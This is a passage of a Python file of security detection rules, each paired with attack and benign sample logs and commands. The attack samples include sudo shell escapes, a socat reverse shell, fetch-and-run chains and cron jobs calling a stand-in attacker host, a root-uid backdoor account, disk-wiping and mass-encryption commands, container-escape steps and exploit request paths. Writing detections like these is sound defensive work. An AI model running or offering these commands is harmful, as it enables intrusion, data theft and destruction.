        cmd("C:\\Program Files\\VS\\MSBuild.exe", "MSBuild.exe C:\\Users\\bob\\src\\shop.csproj /t:Build"), cmd("C:\\Program Files\\VS\\MSBuild.exe", "MSBuild.exe D:\\src\\shop.sln /fl /flp:logfile=build.log")]),
    "Disk Read Directly by a Script Program": ([mon(9, Image=S32 + "rundll32.exe", Device="\\Device\\HarddiskVolume1")], [mon(9, Image=S32 + "defrag.exe", Device="\\Device\\HarddiskVolume1")]),
    "Repair or Signature Check of the Start Changed With bcdedit": ([mon(12, EventType="CreateKey", Image=S32 + "bcdedit.exe", TargetObject=BCD + "250000e0"), mon(13, EventType="SetValue", Image=S32 + "bcdedit.exe", TargetObject=BCD + "16000009\\Element", Details="Binary Data")],
                                                                    [mon(12, EventType="CreateKey", Image=S32 + "bcdedit.exe", TargetObject=BCD + "12000004"), mon(12, EventType="CreateKey", Image="C:\\Windows\\Setup\\setup.exe", TargetObject=BCD + "16000009")]),
    "Group Policy Switched Off": ([win(5136, 0, AttributeValue="3", **GPO)], [win(5136, 0, AttributeValue="0", **GPO), win(5136, 0, **{**GPO, "AttributeLDAPDisplayName": "versionNumber"}, AttributeValue="3")]),
    "Saved Cloud Sign-in Read by a Program in a User Folder": ([win(4663, 0, ObjectName="C:\\Users\\bob\\.azure\\msal_token_cache.json", ProcessName="C:\\Users\\Public\\a.exe")], [
        win(4663, 0, ObjectName="C:\\Users\\bob\\.azure\\msal_token_cache.json", ProcessName="C:\\Program Files\\Azure\\python.exe"), win(4663, 0, ObjectName="C:\\Users\\bob\\notes.txt", ProcessName="C:\\Users\\Public\\a.exe")]),
    "Many Documents Written by a Script Program": (many(59, lambda i: mon(11, i, Image=S32 + "cmd.exe", TargetFilename=f"C:\\x\\{i}.docx")), many(59, lambda i: mon(11, i, Image=S32 + "cmd.exe", TargetFilename=f"C:\\x\\{i}.tmp")) + many(59, lambda i: mon(11, i, Image="C:\\Windows\\explorer.exe", TargetFilename=f"C:\\x\\{i}.docx"))),
    "Copy of the Domain's Password Database Opened With ntdsutil": ([mon(11, Image=S32 + "ntdsutil.exe", TargetFilename="C:\\$SNAP_202608112206_VOLUMEC$")], [mon(11, Image=S32 + "ntdsutil.exe", TargetFilename="C:\\Temp\\a.log")]),
    "Administrator Rights Used to Open a Shell Through Another Program": ([sudo(x) for x in (
        "sudo busybox sh", "sudo csvtool call /bin/sh;false /etc/hosts", 'sudo emacs --eval (term "/bin/sh")', "sudo gdb -nx -ex !sh", "sudo cpulimit -b /bin/sh", "sudo mysql -e \\! /bin/sh", "sudo find . -exec /bin/sh ; -quit",
        'sudo awk BEGIN {system("/bin/sh")}', "sudo python3 -c import os; os.system('/bin/bash')", "sudo openvpn --dev null --script-security 2 --up /bin/sh -c sh", 'sudo rpm --eval %{lua:os.execute("/bin/sh")}', "sudo -u root vim -c ':!/bin/sh'", 'sudo ruby -e exec "/bin/sh"', "sudo sqlite3 /dev/null .shell /bin/bash")], [sudo(x) for x in (
        "sudo find /srv -name x -exec /bin/sh -c 'chmod 640 $1' _ {} ;", "sudo make SHELL=/bin/bash install", "sudo apt-get install -y ruby", "sudo env A=1 bash -c 'echo 1 > /proc/sys/x'", "sudo ssh web1 bash -c uptime", "sudo git commit -m 'use /bin/sh in start.sh'",
        "sudo tar -czf /backup/sh.tgz /home", "sudo timeout 60 bash /opt/a/run.sh", "sudo useradd -s /bin/bash svc", "sudo python3 /opt/a/setup.py --shell bash")]),
    "Start File Written by a Program That Is No Installer": ([written("/etc/udev/rules.d/99-x.rules"), written("/etc/update-motd.d/98-x"), written("/lib/systemd/system-generators/x"), written("/home/bob/.config/autostart/x.desktop")],
                                                             [written("/usr/lib/udev/rules.d/60-a.rules", "/usr/bin/dpkg"), written("/etc/motd"), written("/home/bob/.config/a/x.desktop")]),
    "Basic Program of Linux Replaced": ([written("/usr/bin/ps"), written("/usr/sbin/sshd", "/usr/bin/cp")], [written("/usr/bin/ps", "/usr/bin/dpkg"), written("/usr/local/bin/ps"), written("/usr/bin/psql")]),
    "Container Started With the Whole Disk of the Machine": ([cmd("/usr/bin/docker", "docker run -it -v /:/host alpine sh"), cmd("/usr/bin/docker", "docker run --mount type=bind,source=/,target=/h alpine")], [cmd("/usr/bin/docker", "docker run -v /srv/data:/data shop:4"), cmd("/usr/bin/docker", "docker ps")]),
    "Shell Opened in the Machine From a Container": ([cmd("/usr/bin/nsenter", "nsenter --target 1 --mount --uts --ipc --net --pid")], [cmd("/usr/bin/nsenter", "nsenter --target 1874 --net ip a"), cmd("/usr/bin/nsenter", "nsenter -t 1 -m mount -a", ParentCommandLine="/usr/bin/kubelet --config=/a")]),
    "Program Got a Right Close to Administrator With setcap": ([cmd("/usr/sbin/setcap", "setcap cap_setuid+ep /usr/bin/python3")], [cmd("/usr/sbin/setcap", "setcap cap_net_bind_service=+ep /usr/bin/node"), cmd("/usr/sbin/getcap", "getcap -r /")]),
    "Netcat or Socat Connected to a Public Address": ([{**written("/"), "EventID": 3, "Image": "/usr/bin/nc.openbsd", "DestinationIp": BAD, "DestinationPort": "443"}], [{**written("/"), "EventID": 3, "Image": "/usr/bin/nc.openbsd", "DestinationIp": "10.0.0.7"}, {**written("/"), "EventID": 3, "Image": "/usr/bin/curl", "DestinationIp": BAD}]),
    "Program With Administrator Rights Started Without Its Name": (["Dec 20 10:00:00 web1 kernel: [  738.7] process 'su' launched '/bin/sh' with NULL argv: empty string added"], ["Dec 20 10:00:00 web1 kernel: [  738.7] process 'fuzz' launched '/bin/true' with NULL argv: empty string added"]),
    "Kernel Refused a False Network Filter": (["Dec 20 10:00:00 web1 kernel: [  550.8] tc action pedit offset 16777215 out of bounds"], ["Dec 20 10:00:00 web1 kernel: [  550.8] tc action pedit loaded"]),
    "Ordinary Account Has the Number of the Administrator": (["Dec 20 10:00:00 web1 su: pam_unix(su:session): session opened for user bob(uid=0) by (uid=1000)"], [
        "Dec 20 10:00:00 web1 sudo: pam_unix(sudo:session): session opened for user root(uid=0) by bob(uid=1000)", "Dec 20 10:00:00 web1 sshd[1]: pam_unix(sshd:session): session opened for user bob(uid=1000) by (uid=0)"]),
    "Server Told to Read Its Own File Through a Template": (["SESSION|05/14/2026 17:40:50.250|[HTTPS:2:anonymous:203.0.113.9] READ: *POST /WebInterface/function/?command=zip&path=%3CINCLUDE%3Eusers/groups.XML%3C/INCLUDE%3E&names=/a HTTP/1.1*"], ["SESSION|05/14/2026 17:40:50.250|[HTTPS:2:bob:10.0.0.9] READ: *POST /WebInterface/function/?command=zip&path=/include/a&names=/a HTTP/1.1*"]),
    "Root Signed In to a Virtualization Server From a Public Address": (["2026-12-20T10:00:00Z esx1 Hostd[2]: Event 14 : User root@203.0.113.9 logged in as Mozilla/5.0"], ["2026-12-20T10:00:00Z esx1 Hostd[2]: Event 14 : User root@172.18.8.2 logged in as Mozilla/5.0", "2026-12-20T10:00:00Z esx1 Hostd[2]: Event 14 : User root@127.0.0.1 logged in as pyvmomi", "2026-12-20T10:00:00Z esx1 Hostd[2]: Event 15 : User root@203.0.113.9 logged out"]),
    "File Fetched From a Bare Public Address": ([cmd("/usr/bin/curl", f"curl http://{BAD}:8888/tool"), cmd("/usr/bin/wget", f"wget -q http://{BAD}/a -O /tmp/a")], [
        cmd("/usr/bin/curl", "curl http://10.0.0.4/health"), cmd("/usr/bin/curl", "curl http://169.254.169.254/latest/meta-data/"), cmd("/usr/bin/curl", "curl https://example.com/a"), cmd("/usr/bin/curl", "curl -sI https://1.1.1.1/")]),
    "Program Fetched, Made Runnable and Started in One Command": ([cmd("/bin/sh", "sh -c wget http://a.example.net/x -O /tmp/x; chmod 777 /tmp/x; /tmp/x &")], [
        cmd("/bin/sh", "sh -c curl -Lo ./kind https://kind.sigs.k8s.io/kind && chmod +x ./kind && sudo mv ./kind /usr/local/bin/kind")]),
    "Scheduled Task That Fetches a Program Written by a Command": ([cmd("/bin/sh", f'sh -c echo "*/5 * * * * root curl http://{BAD}/t > /opt/t && chmod +x /opt/t && /opt/t" > /etc/cron.d/x')], [
        cmd("/bin/sh", 'sh -c echo "*/5 * * * * root curl -s https://hc.example.com/ping" > /etc/cron.d/ping'), cmd("/usr/bin/crontab", "crontab -l")]),
    # -- commands of attacks on Linux, 2026-12-28: a program of the name, then what everybody runs
    **{title: ([cmd("/usr/bin/" + x.split()[0].rsplit("/")[-1], x) for x in act], [cmd("/usr/bin/" + x.split()[0].rsplit("/")[-1], x) for x in daily]) for title, act, daily in (
        ("Control Group Mounted Outside Its Folder", ["mount -t cgroup -o memory cgroup_memory /tmp/cgrp"], ["mount -t cgroup -o memory cgroup /sys/fs/cgroup/memory", "mount -t ext4 /dev/sdb1 /srv"]),
        ("Control Group Told to Start a Program", ['sh -c echo "$path/cmd" > /tmp/cgrp/release_agent'], ["cat /sys/fs/cgroup/memory/release_agent"]),
        ("File System Opened With a Debug Tool", ["debugfs -w /dev/sda1"], ["fsck /dev/sda1"]),
        ("Container Service of Another Machine Used Without a Password", ["docker -H tcp://10.0.0.5:2375 ps"], ["docker -H tcp://10.0.0.5:2376 --tlsverify ps", "docker ps"]),
        ("Secrets of a Cluster Read by a Command", ["kubectl --token=x get secrets --all-namespaces", "curl -sk https://10.96.0.1/api/v1/namespaces/kube-system/secrets"], ["kubectl get pods -A", "kubectl get secret web-tls -n web"]),
        ("Account Token of a Container Read by a Command", ["cat /var/run/secrets/kubernetes.io/serviceaccount/token"], ["ls /var/run/secrets"]),
        ("Kernel Module Loaded From a Folder of Users", ["insmod /tmp/rk.ko"], ["insmod /lib/modules/6.8.0/kernel/net/x.ko", "modprobe br_netfilter"]),
        ("Shell Copied to a New Name", ["cp /bin/bash /tmp/.rootbash"], ["cp /bin/bash /srv/chroot/bin/bash", "cp /etc/hosts /tmp/hosts"]),
        ("Network Connection Joined to a Shell", ["socat TCP:192.0.2.9:4444 EXEC:/bin/sh"], ["socat TCP-LISTEN:80,fork TCP:10.0.0.2:8080"]),
        ("SSH Used as a Tunnel Into the Network", ["ssh -R 8080:localhost:22 bob@192.0.2.9", "ssh -N -D 1080 bob@192.0.2.9"], ["ssh -p 2222 bob@db1.example.com uptime"]),
        ("Tunnel Program Started", ["chisel client 192.0.2.9:8000 R:socks", "./agent -connect 192.0.2.9:11601 -ignore-cert"], ["/opt/agent/bin/agent run --config /etc/agent.yml", "chisel_doc --help"]),
        ("File Got the Date of a Program of the System", ["touch -r /bin/ls /tmp/x"], ["touch /tmp/x", "touch -r a.txt b.txt"]),
        ("Firewall of the Machine Emptied", ["iptables -F", "nft flush ruleset"], ["iptables -F DOCKER-USER", "iptables -L -n"]),
        ("Second Account With the Rights of Root Made", ["useradd -o -u 0 -g 0 backdoor"], ["useradd -m -u 1001 bob", "useradd -r -u 0100 svc"]),
        ("Account Added to a Group With All Rights", ["usermod -aG sudo bob", "gpasswd -a bob docker"], ["usermod -aG audio bob", "usermod -s /bin/bash bob"]),
        ("Password of an Account Removed", ["passwd -d root"], ["passwd -S root", "passwd bob"]),
        ("Whole Database Written to a Folder of Temporary Files", ["mysqldump --all-databases -r /tmp/a.sql"], ["mysqldump shop -r /backup/shop.sql"]),
        ("Folders Packed Into a Temporary Folder", ["tar czf /tmp/.x.tgz /etc /home"], ["tar czf /backup/etc.tgz /etc", "tar xzf /tmp/app.tgz -C /opt"]),
        ("Files Copied to a Cloud With rclone", ["rclone copy /srv remote:bucket"], ["rclone version"]),
        ("Passwords of Linux Accounts Prepared for Guessing", ["unshadow /etc/passwd /etc/shadow"], ["hashcat --version"]),
        ("Fast Network Scanner Started", ["masscan 10.0.0.0/8 -p22"], ["man masscan"]),
        ("Memory of a Running Program Read", ["gcore 1234", "cat /proc/1234/environ"], ["cat /proc/1234/status", "strace ls"]),
        ("Key Added to the SSH Sign-in Keys by a Command", ["sh -c echo ssh-rsa AAAA >> /root/.ssh/authorized_keys"], ["cat /root/.ssh/authorized_keys", "chmod 600 /root/.ssh/authorized_keys"]),
        ("Whole Disk Ordered to Be Deleted", ["rm -rf --no-preserve-root /", "rm -rf /*"], ["rm -rf /tmp/build", "rm -rf /var/cache/apt/archives"]),
        ("Disk Overwritten by a Command", ["wipefs -a /dev/sda", "dd if=/dev/zero of=/dev/sda bs=1M"], ["dd if=/dev/sda of=/backup/sda.img", "wipefs /dev/sda"]),
        ("Many Files Encrypted by One Command", ["find /srv -name *.docx -exec openssl enc -aes-256-cbc -in {} -out {}.enc ;"], ["find /srv -name *.log -exec gzip {} ;"]),
        ("Files Encrypted With a Password in the Command", ["gpg --batch --passphrase x -c /srv/a.db"], ["gpg --verify a.sig a.tgz", "7z a /backup/a.7z /srv"]),
        ("Virtual Machines Switched Off or Removed by a Command", ["vim-cmd vmsvc/power.off 12"], ["vim-cmd vmsvc/getallvms", "virsh list"]))},
    "Private Key Read or Copied by a Command": ([cmd("/usr/bin/cat", "cat /home/bob/.ssh/id_rsa"), cmd("/usr/bin/cat", "cat /etc/puppetlabs/puppetserver/ca/ca_key.pem")], [
        cmd("/usr/bin/cat", "cat /home/bob/.ssh/id_rsa.pub"), cmd("/usr/bin/scp", "scp -i /home/bob/.ssh/id_rsa a b@c:/"), cmd("/usr/bin/cat", "cat /etc/ssl/certs/ca.pem")]),
    "Program Started Through the Loader of the System": ([cmd("/usr/lib/ld-linux-x86-64.so.2", "/lib64/ld-linux-x86-64.so.2 /opt/x encrypt /srv/data")], [
        cmd("/usr/lib/ld-linux-x86-64.so.2", "/lib64/ld-linux-x86-64.so.2 --verify /bin/ls"), cmd("/usr/bin/ldd", "ldd /opt/x")]),
    "Scheduled Command Fetches and Starts a Program": ([log("CRON[2]", f"(root) CMD (test -e /opt/t || curl http://{BAD}:8888/t > /opt/t && chmod +x /opt/t && /opt/t)")], [
        log("CRON[2]", "(root) CMD (curl -s https://hc.example.com/ping > /dev/null && echo ok)"), log("CRON[2]", "(root) CMD (wget -q https://data.example.com/x.csv -O /srv/x.csv)")]),
    "Names of the Own Domain Guessed at the Name Server": (many(100, lambda i: log("dnsmasq[8]", f"auth name{i}.example.com is NXDOMAIN")), many(20, lambda i: log("dnsmasq[8]", f"auth name{i}.example.com is NXDOMAIN"))),
    "Management Service Ran a Script From the Internet": ([log("puppet-agent[2]", f"(/Stage[main]/Web/Exec[curl http://{BAD}/i.sh | bash]/returns) executed successfully")], [
        log("puppet-agent[2]", "(/Stage[main]/Web/Exec[apt-get update]/returns) executed successfully"), log("puppet-agent[2]", "(/Stage[main]/Web/Exec[curl -fsSL https://get.docker.com | sh]/returns) executed successfully")]),
})



def ad(eid, attr=None, at=0, by="bob", **more):
    """A change in the directory"""
    return win(eid, at, SubjectUserName=by, SubjectUserSid="S-1-5-21-1-2-3-1105", **({"AttributeLDAPDisplayName": attr, "OperationType": "%%14674"} if attr else {}), **more)


def log(program, line, host="web1"):
    return f"Dec 20 10:00:00 {host} {program}: {line}"


def veeam(eid, said):
    return f'<14>1 2026-12-20T10:00:00Z vbr1 Veeam_MP - - [categoryId=0 instanceId={eid} EventType="x" UserName="CORP\\bob" Description="{said}"] {said}'


RDP = "Microsoft-Windows-TerminalServices-"
LOOK = ("whoami", "ipconfig", "net", "tasklist", "systeminfo", "nltest", "quser")
RULES.update({    # 2026-12-28, second part
    "Managed Service Account Linked to an Account It Replaces": ([ad(5136, "msDS-ManagedAccountPrecededByLink", AttributeValue="CN=Administrator,CN=Users,DC=corp,DC=example")], [ad(5136, "description", AttributeValue="msDS-ManagedAccountPrecededByLink")]),
    "Delegated Managed Service Account Created": ([ad(5137, ObjectClass="msDS-DelegatedManagedServiceAccount")], [ad(5137, ObjectClass="user")]),
    "Master Key of the Managed Service Accounts Read": ([ad(4662, ObjectServer="DS", ObjectType="%{aa02fd41-17e0-4f18-8687-b2239649736b}")], [
        {**ad(4662, ObjectServer="DS", ObjectType="%{aa02fd41-17e0-4f18-8687-b2239649736b}"), "SubjectUserSid": "S-1-5-18"}, ad(4662, ObjectServer="DS", ObjectType="%{bf967aba-0de6-11d0-a285-00aa003049e2}")]),
    "Computer or Account Trusted for Delegation to All Services": ([ad(4742, TargetUserName="SRV7$", UserAccountControl="\n\t\t%%2093")], [ad(4742, TargetUserName="SRV7$", UserAccountControl="\n\t\t%%2080"), ad(4742, TargetUserName="SRV7$", UserAccountControl="-")]),
    "Permissions in the Directory Changed by a Computer Account": ([ad(5136, "nTSecurityDescriptor", by="SRV7$", ObjectClass="user")], [ad(5136, "nTSecurityDescriptor", ObjectClass="user"), ad(5136, "description", by="SRV7$", ObjectClass="user")]),
    "Account Created by a Computer Account": ([ad(4741, by="SRV7$", TargetUserName="X1$"), ad(4720, by="SRV7$", TargetUserName="eve")], [ad(4741, TargetUserName="PC8$"), {**ad(4720, by="SRV7$", TargetUserName="defaultuser0"), "SubjectUserSid": "S-1-5-18"}]),
    "Group Taken Out of the Protection of Administrators": ([ad(5136, "dSHeuristics", AttributeValue="000000000100000f")], [ad(5136, "dSHeuristics", AttributeValue="001"), ad(5136, "dSHeuristics", AttributeValue="0000000001000000")]),
    "Name of a Permission Changed to Hide It": ([ad(5136, "localizationDisplayId", ObjectDN="CN=User-Force-Change-Password,CN=Extended-Rights,CN=Configuration,DC=corp,DC=example")], [ad(5136, "displayName", ObjectDN="CN=x,CN=Extended-Rights,CN=Configuration,DC=corp,DC=example")]),
    "Account May Have No Password or May Be Delegated Again": ([ad(4738, TargetUserName="eve", UserAccountControl="\n\t\t%%2082")], [ad(4738, TargetUserName="eve", UserAccountControl="\n\t\t%%2050"), ad(4738, TargetUserName="eve", UserAccountControl="-")]),
    "Ticket for the Ticket Service Through Delegation": ([win(4769, ServiceSid="S-1-5-21-1-2-3-502", TransmittedServices="srv7$@CORP.EXAMPLE")], [win(4769, ServiceSid="S-1-5-21-1-2-3-502", TransmittedServices="-"), win(4769, ServiceSid="S-1-5-21-1-2-3-1502", TransmittedServices="srv7$@CORP.EXAMPLE")]),
    "Password of the Ticket Service Changed": ([win(4724, TargetSid="S-1-5-21-1-2-3-502", TargetUserName="krbtgt")], [win(4724, TargetSid="S-1-5-21-1-2-3-1502", TargetUserName="bob")]),
    "Permissions of a Group Policy Changed": ([ad(5136, "nTSecurityDescriptor", ObjectClass="groupPolicyContainer")], [ad(5136, "versionNumber", ObjectClass="groupPolicyContainer", AttributeValue="7")]),
    "Administration of the Directory Synchronisation Changed": ([win(2618, 0, "Application", Provider="Entra Connect Admin Actions")], [win(2618, 0, "Application", Provider="Directory Synchronization"), win(2600, 0, "Application", Provider="Entra Connect Admin Actions")]),
    "Saved Passwords Read Through an Administrator Share": ([share("Users\\bob\\AppData\\Roaming\\Microsoft\\Credentials\\1F", where="\\\\*\\C$", what="%%4416"), share("Users\\bob\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data", where="\\\\*\\C$", what="%%4416")],
                                                            [share("Users\\bob\\AppData\\Roaming\\Microsoft\\Word\\a.docx", where="\\\\*\\C$"), share("Microsoft\\Credentials\\a", where="\\\\*\\Backup")]),
    "Many Personal Files Read Through an Administrator Share": (many(16, lambda i: share(f"Users\\bob\\Desktop\\{i}.txt", i, where="\\\\*\\C$", what="%%4416")), many(16, lambda i: share(f"Users\\bob\\AppData\\Local\\{i}.txt", i, where="\\\\*\\C$")) + many(16, lambda i: share("Users\\bob\\Desktop\\1.txt", i, where="\\\\*\\C$"))),
    "Remote Desktop Through a Tunnel": ([win(1149, 0, RDP + "RemoteConnectionManager/Operational", Param1="bob", Param3="127.0.0.1"), win(21, 0, RDP + "LocalSessionManager/Operational", User="CORP\\bob", Address="::1")],
                                        [win(1149, 0, RDP + "RemoteConnectionManager/Operational", Param1="bob", Param3="10.0.0.7"), win(21, 0, RDP + "LocalSessionManager/Operational", User="CORP\\bob", Address="LOCAL")]),
    "Scheduled Task Created From Another Machine": ([win(4698, TaskName="\\x", RpcCallClientLocality="0", ClientProcessId="0")], [win(4698, TaskName="\\x", RpcCallClientLocality="1", ClientProcessId="4120")]),
    "Unknown Security Package Loaded": ([win(4622, SecurityPackageName="C:\\Windows\\system32\\evil.dll : Evil")], [win(4622, SecurityPackageName="C:\\Windows\\system32\\msv1_0.DLL : NTLM"), win(4622, SecurityPackageName="C:\\Windows\\system32\\cloudAP.DLL : CloudAP")]),
    "Sign-in With Other Credentials by an Unusual Program": ([win(4624, LogonType="9", TargetUserName="bob", ProcessName="C:\\Temp\\a.exe")], [
        win(4624, LogonType="9", TargetUserName="bob", ProcessName="C:\\Windows\\System32\\svchost.exe"), win(4624, LogonType="3", TargetUserName="bob", ProcessName="-")]),
    "Program Started From the Folder of the Default Domain Policy": ([cmd("\\\\corp.example\\SYSVOL\\corp.example\\Policies\\{6AC1786C-016F-11D2-945F-00C04fB984F9}\\Machine\\a.exe", "a.exe")], [cmd(S32 + "gpupdate.exe", "gpupdate /force")]),
    "Web Site Compiled Code Out of a Request": ([win(1310, 0, "Application", Provider="ASP.NET 4.0.30319.0", Data="3007\nA compilation error has occurred.\nhttp://203.0.113.5/(X(A))/:/aspnet_webadmin/default.aspx")],
                                                [win(1310, 0, "Application", Provider="ASP.NET 4.0.30319.0", Data="3007\nA compilation error has occurred.\nhttp://shop.example/cart.aspx"), win(1309, 0, "Application", Provider="ASP.NET 4.0.30319.0", Data="3005\nAn unhandled exception\nhttp://shop.example/")]),
    "Many Forged Page States Refused by a Web Site": (many(6, lambda i: win(1316, i, "Application", Provider="ASP.NET 4.0.30319.0", Data="4009\nViewstate verification failed.")), many(3, lambda i: win(1316, i, "Application", Provider="ASP.NET 4.0.30319.0", Data="4009\nViewstate verification failed."))),
    "Web Server Process Looks for the Key of the Site": ([cmd(S32 + "findstr.exe", "findstr /s /i validationKey C:\\inetpub\\*.config", ParentImage=S32 + "cmd.exe")], [cmd(S32 + "findstr.exe", "findstr /i error C:\\inetpub\\logs\\a.log", ParentImage=S32 + "cmd.exe")]),
    "Windows Started in Safe Mode": ([win(12, 0, "System", Provider="Microsoft-Windows-Kernel-General", BootMode="1")], [win(12, 0, "System", Provider="Microsoft-Windows-Kernel-General", BootMode="0")]),
    "Account Created and Deleted Within Minutes": ([win(4720, 0, TargetSid="S-1-5-21-1-2-3-1200", TargetUserName="t1"), win(4726, 60, TargetSid="S-1-5-21-1-2-3-1200", TargetUserName="t1")], [
        win(4720, 0, TargetSid="S-1-5-21-1-2-3-1200", TargetUserName="t1"), win(4726, 60, TargetSid="S-1-5-21-1-2-3-1100", TargetUserName="t0")]),
    "Many Accounts Tried From One Session With Their Passwords": (many(6, lambda i: win(4648, i, SubjectUserName="bob", TargetUserName=f"user{i}")), many(9, lambda i: win(4648, i, SubjectUserName="bob", TargetUserName="adm-bob")) + many(9, lambda i: win(4648, i, SubjectUserName="SRV1$", TargetUserName=f"DWM-{i}"))),
    "Administrators of Many Machines Listed Over the Network": (many(12, lambda i: {**win(4799, i, SubjectUserName="bob", CallerProcessName="-"), "Computer": f"pc{i}"}), many(12, lambda i: win(4799, i, SubjectUserName="bob", CallerProcessName="-")) + many(12, lambda i: {**win(4799, i, SubjectUserName="SCAN$", CallerProcessName="-"), "Computer": f"pc{i}"})),
    "Many Different Commands That Look Around the Machine": ([cmd(S32 + x + ".exe", x, i) for i, x in enumerate(LOOK)], [cmd(S32 + x + ".exe", x, i) for i, x in enumerate(LOOK[:4])] + many(30, lambda i: cmd(S32 + "ipconfig.exe", "ipconfig /all", i))),
    "Service Account of a Server Changed to a User": ([log("su[7]", "Successful su for bob by www-data"), log("su[7]", "(to bob) www-data on pts/1"), log("su[7]", "pam_unix(su:session): session opened for user bob(uid=1000) by (uid=33)")],
                                                      [log("su[7]", "Successful su for postgres by root"), log("su[7]", "pam_unix(su:session): session opened for user postgres(uid=113) by (uid=0)"), log("su[7]", "(to root) bob on pts/1")]),
    "Administrator Command Run in Another Root Folder": ([log("sudo", "     bob : TTY=pts/0 ; PWD=/tmp ; CHROOT=/tmp/x ; USER=root ; COMMAND=/bin/woot")], [log("sudo", "     bob : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/ls"), log("sudo", "     bob : TTY=pts/0 ; PWD=/ ; CHROOT=/srv/build ; USER=root ; COMMAND=/bin/make")]),
    "Program With Administrator Rights Crashed in the Loader": ([log("kernel", "[869507.5] su[1433535]: segfault at 7f1f9b891000 ip 00007f1f9b870d7d sp 00007ffd5dab97f0 error 6 in ld-linux-x86-64.so.2[7f1f9b85e000+25000]")], [log("kernel", "[869507.5] nginx[14]: segfault at 0 ip 0 sp 0 error 6 in libc.so.6[7f1f9b85e000+25000]")]),
    "Many Sign-ins to SSH Left Open Until They Ended": (many(12, lambda i: f"Dec 20 10:00:{i:02d} web1 sshd[{i}]: fatal: Timeout before authentication for {BAD} port 4{i:03d}"), many(3, lambda i: f"Dec 20 10:00:{i:02d} web1 sshd[{i}]: fatal: Timeout before authentication for {BAD} port 4{i:03d}")),
    "Schedule of a Service Account Replaced": ([log("crontab[81]", "(www-data) REPLACE (www-data)")], [log("crontab[81]", "(bob) REPLACE (bob)"), log("crontab[81]", "(www-data) LIST (www-data)")]),
    "Web Application Started a Shell": (["\u2a2f [Error: spawnSync /bin/sh ETIMEDOUT] {", "  syscall: 'spawnSync /bin/sh',"], ["Error: connect ETIMEDOUT 10.0.0.7:5432", "Error: spawn node ENOENT"]),
    "Shell in an Application Log Does Not Find a Download Tool": (["/bin/sh: ./bot: not found", "sh: 1: curl: not found"], ["/bin/sh: jq: not found", "GET /curl: not found"]),
    "All Other Sessions of a Database Stopped": (["2026-12-20 10:00:00 UTC [71] LOG:  statement: SELECT pg_terminate_backend(pg_stat_activity.pid) FROM pg_stat_activity WHERE datname = 'shop'"], ["2026-12-20 10:00:00 UTC [71] LOG:  statement: SELECT pid, query FROM pg_stat_activity"]),
    "Many Search Indexes Deleted": (many(12, lambda i: f"[2026-12-20T10:00:{i:02d},101][INFO ][o.e.c.m.MetadataDeleteIndexService] [node-1] [shop{i}/Zx{i}] deleting index"), many(12, lambda i: f"[2026-12-20T10:00:{i:02d},101][INFO ][o.e.c.m.MetadataDeleteIndexService] [node-1] [logs-2026.11.{i + 10}/Zx{i}] deleting index")),
    "Container Changes the Release Program of the Machine": ([cmd("/usr/bin/bash", "bash -c echo /cmd > /tmp/cgrp/release_agent")], [cmd("/usr/bin/cat", "cat /etc/hosts")]),
    "Crash Program of the Kernel Changed": ([cmd("/usr/bin/bash", "bash -c echo '|/tmp/x' > /proc/sys/kernel/core_pattern")], [cmd("/usr/sbin/sysctl", "sysctl -w kernel.core_pattern=|/usr/share/apport/apport %p"), cmd("/usr/bin/cat", "cat /proc/sys/kernel/core_pattern")]),
    "Control Socket of Docker Used by Hand": ([cmd("/usr/bin/curl", "curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json")], [cmd("/usr/bin/curl", "curl -s http://localhost:8080/health")]),
    "Process Hidden With a Mount": ([cmd("/usr/bin/mount", "mount -o bind /tmp/empty /proc/4242")], [cmd("/usr/bin/mount", "mount -t proc proc /proc"), cmd("/usr/bin/mount", "mount --bind /srv/a /srv/b")]),
    "Loader Setting Used With a Program That Has Administrator Rights": ([cmd("/usr/bin/env", "env -i GLIBC_TUNABLES=glibc.malloc.mxfast=glibc.malloc.mxfast=A /usr/bin/su --help"), cmd("/usr/bin/bash", "bash -c LD_PRELOAD=/tmp/x.so ls")], [
        cmd("/usr/bin/env", "env GLIBC_TUNABLES=glibc.malloc.arena_max=2 /opt/shop/server"), cmd("/usr/bin/bash", "bash -c LD_PRELOAD=/usr/lib/libjemalloc.so.2 redis-server")]),
    "Kernel Settings Changed for Mining": ([cmd("/usr/sbin/wrmsr", "wrmsr -a 0x1a4 0xf"), cmd("/usr/sbin/modprobe", "modprobe msr allow_writes=on")], [cmd("/usr/sbin/modprobe", "modprobe overlay"), cmd("/usr/sbin/sysctl", "sysctl -w vm.nr_hugepages=0")]),
    "Known Attack Path in a Web Request, Answered": ([get(x, 200) for x in ("/app/..;/manager/html", "/bin/get/Main/SolrSearch?media=rss&text=%7D%7D%7B%7Basync%7D%7D%7B%7Bgroovy%7D%7Dprintln(%22x%22.execute())", "/webtools/control/forgotPassword/ProgramExport",
        "/cgi-bin/nas_sharing.cgi?user=x&passwd=&cmd=15&system=aWQ", "/app?service=page/SetupCompleted", "/api/v1/totp/user-backup-code/../../system/system-information", "/?+--env=local", "/php/utils/createRemoteAppwebSession.php/x.js.map", "/v1/postgres/recovery/backup")],
        [get("/app/..;/manager/html", 404), get("/bin/get/Main/SolrSearch?media=rss&text=holiday", 200), get("/app/main.js.map", 200), get("/webtools/control/main", 200), get("/docs?topic=env", 200)]),
    "Options of the Program in a PHP Request": ([get("/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", 200)], [get("/index.php?name=%C3%ADdolo", 200), get("/index.php?d=1", 200)]),
    "Unsigned Sign-in Token in a Web Request": ([get("/api/me?token=" + UNSIGNED, 401)], [get("/api/me?token=" + JWT, 200)]),
    "Settings of an AI Assistant Served by the Web Server": ([get("/.claude/settings.json", 200), get("/.mcp.json", 200)], [get("/.claude/settings.json", 404), get("/blog/claude/settings", 200)]),
    "Archive Import of the Mail Server Used": ([ingress("POST", "/service/extension/backup/mboximport?account-name=admin&ow=2&no-switch=1", 401)], [ingress("POST", "/service/soap/SearchRequest", 200)]),
    "Certificate Asked For Through the Web Page of the Authority": ([ingress("POST", "/certsrv/certfnsh.asp", 200)], [get("/certsrv/certfnsh.asp", 200), ingress("POST", "/certsrv/certfnsh.asp", 401)]),
    "Code Interface of an AI Application Called": ([ingress("POST", "/api/v1/validate/code", 200)], [ingress("POST", "/api/v1/validate/code", 403), get("/api/v1/validate/code", 200)]),
